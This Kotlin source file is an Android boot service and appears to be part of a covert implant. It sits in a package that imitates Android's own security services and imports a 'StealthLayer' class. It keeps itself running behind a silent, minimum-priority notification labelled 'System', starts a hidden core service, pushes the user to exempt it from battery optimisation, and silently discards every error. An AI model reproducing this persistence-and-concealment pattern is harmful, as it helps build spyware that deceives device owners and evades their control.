package com.android.security.services.core

import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import androidx.core.app.NotificationCompat
import com.android.security.services.system.StealthLayer

class BootService : Service() {
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            val chan = NotificationChannel("boot_ch", "Boot", NotificationManager.IMPORTANCE_MIN).apply {
                setSound(null, null); setShowBadge(false)
            }
            val nm = getSystemService(NOTIFICATION_SERVICE) as? NotificationManager ?: return START_STICKY
            nm.createNotificationChannel(chan)
            val notif = NotificationCompat.Builder(this, "boot_ch")
                .setContentTitle("System")
                .setContentText("Starting")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setSilent(true)
                .build()
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                startForeground(7777, notif, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
            } else {
                startForeground(7777, notif)
            }
        } catch (_: Exception) {}

        try {
            val core = CoreService.getInstance()
            if (!core.isReady()) {
                core.init(this)
                core.startServices()
            }
        } catch (_: Exception) {}

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val pm = getSystemService(Context.POWER_SERVICE) as? android.os.PowerManager
                if (pm != null && !pm.isIgnoringBatteryOptimizations(packageName)) {
                    val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                        data = Uri.parse("package:$packageName")
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                }
            }
        } catch (_: Exception) {}

        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
